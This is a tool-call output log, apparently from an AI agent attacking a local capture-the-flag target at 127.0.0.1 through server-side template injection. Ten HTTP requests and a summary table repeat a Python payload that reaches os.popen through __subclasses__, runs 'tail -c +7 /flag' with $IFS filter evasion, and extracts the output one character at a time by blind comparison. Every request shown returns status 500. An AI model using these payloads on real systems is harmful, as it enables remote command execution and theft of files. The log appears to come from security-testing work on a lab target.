GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3668012577.txt

--- Request #9 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B90%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B90%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 152ms
request #9 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B90%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1147378955.txt

--- Request #10 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B97%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B97%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 132ms
request #10 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B97%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2457501389.txt

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29 | 500 | 265 | 155ms | 
2 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29 | 500 | 265 | 147ms | 
3 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29 | 500 | 265 | 163ms | 
4 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29 | 500 | 265 | 140ms | 
5 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29 | 500 | 265 | 153ms | 
6 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29 | 500 | 265 | 156ms | 
7 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29 | 500 | 265 | 143ms | 
8 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29 | 500 | 265 | 151ms | 
9 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B90%29%29 | 500 | 265 | 152ms | 
10 | /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B97%29%29 | 500 | 265 | 132ms | 

[info] multi-packet summary: requests=10, sent=10, responses=10, filtered=0, errors=0, status=map[500:10]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/79_do_http_request_pos7_ord_binary/manifest.json)
